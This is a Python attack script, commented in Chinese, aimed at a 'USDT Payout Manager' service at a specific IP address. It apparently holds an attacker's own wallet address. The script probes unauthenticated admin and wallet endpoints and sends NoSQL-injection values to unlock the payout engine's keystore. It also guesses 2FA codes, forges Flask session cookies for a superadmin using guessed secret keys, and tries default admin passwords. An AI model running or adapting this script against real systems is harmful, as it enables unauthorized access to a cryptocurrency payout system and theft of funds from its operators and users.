#!/usr/bin/env python3
# USDT Payout Manager (45.76.149.22:8090) 未授权/会话伪造/引擎解锁 探测
import json, time, base64, re
import requests, urllib3
urllib3.disable_warnings()
BASE = 'http://45.76.149.22:8090'
OURT = 'TJsYAEpuECfwpq18Ju3j6iUcmcxr64gT5p'

def S():
    s = requests.Session(); s.verify = False
    s.proxies = {"http": None, "https": None}
    s.headers['User-Agent'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36'
    return s

def call(path, method='GET', body=None, cookie=None, t=15):
    try:
        h = {'Content-Type': 'application/json'} if body is not None else {}
        if cookie:
            h['Cookie'] = cookie
        r = S().request(method, BASE + path, headers=h,
                        data=json.dumps(body) if body is not None else None, timeout=t)
        return r.status_code, r.text[:800], dict(r.headers)
    except Exception as e:
        return 'ERR', str(e)[:80], {}

def out(tag, obj):
    print('PAYRESULT ' + json.dumps({'t': tag, **obj}, ensure_ascii=False))

# 0 baseline
c, b, h = call('/api/me')
out('me', {'code': c, 'body': b[:400]})
c, b, h = call('/')
out('root', {'code': c, 'len': len(b), 'title': (re.search(r'<title>(.*?)</title>', b) or [None, ''])[1] if isinstance(b, str) else ''})

# 1 anon endpoint matrix
EPS = ['/api/engine/keystore', '/api/engine/unlock', '/api/engine/lock', '/api/engine/halt',
       '/api/engine/balances', '/api/engine/config', '/api/wallets', '/api/transfers',
       '/api/queue', '/api/users', '/api/settings', '/api/audit', '/api/summary', '/api/me']
for e in EPS:
    c, b, h = call(e)
    out('get' + e, {'code': c, 'body': b[:220]})
    time.sleep(0.6)
for e in ['/api/engine/unlock', '/api/engine/lock', '/api/engine/halt', '/api/engine/keystore']:
    for body in [{'passphrase': ''}, {'passphrase': None}, {'passphrase': True},
                 {'passphrase': []}, {'passphrase': {'$ne': None}}]:
        c, b, h = call(e, 'POST', body)
        out('post' + e, {'body_sent': body, 'code': c, 'resp': b[:220]})
        time.sleep(0.6)

# 2 enroll / 2fa
for code in ['', '000000', '123456', 'admin']:
    for e in ['/api/auth/enroll', '/api/auth/2fa']:
        c, b, h = call(e, 'POST', {'code': code})
        out(e, {'code_sent': code, 'code': c, 'resp': b[:200]})
        time.sleep(0.5)

# 3 session forgery
try:
    from itsdangerous import URLSafeTimedSerializer
    cands = ['usdt-payout', 'payout-secret', 'changeme', 'dev', 'secret', 'super-secret',
             'flask-secret', 'payout', 'usdt', 'admin', 'USDT Payout Manager']
    payloads = [{'user_id': 1, 'username': 'admin', 'is_superadmin': True, 'role': 'superadmin'},
                {'uid': 1, 'user': 'admin', 'superadmin': True},
                {'id': 1, 'username': 'admin', 'role': 'superadmin'}]
    for k in cands:
        for p in payloads:
            try:
                ser = URLSafeTimedSerializer(k, salt='cookie-session')
                v = ser.dumps(p)
                c, b, h = call('/api/me', cookie='session=' + v)
                out('forge', {'key': k, 'payload': p, 'code': c, 'resp': b[:200]})
                if c == 200 and 'superadmin' in b.lower():
                    break
            except Exception as e:
                pass
            time.sleep(0.3)
except Exception as e:
    out('forge_import', {'err': str(e)[:100]})

# 4 bounded login
for u, p in [('admin', 'admin123'), ('admin', 'admin'), ('superadmin', 'admin123'),
             ('owner', 'password'), ('manager', '123456')]:
    c, b, h = call('/api/auth/login', 'POST', {'username': u, 'password': p})
    out('login', {'u': u, 'p': p, 'code': c, 'resp': b[:200], 'retry_after': h.get('Retry-After')})
    time.sleep(2)

# 5 re-read anything that opened
for e in ['/api/engine/balances', '/api/wallets', '/api/engine/config', '/api/users']:
    c, b, h = call(e)
    out('final' + e, {'code': c, 'body': b[:600]})
    time.sleep(0.8)
print('PAYRESULT_END')
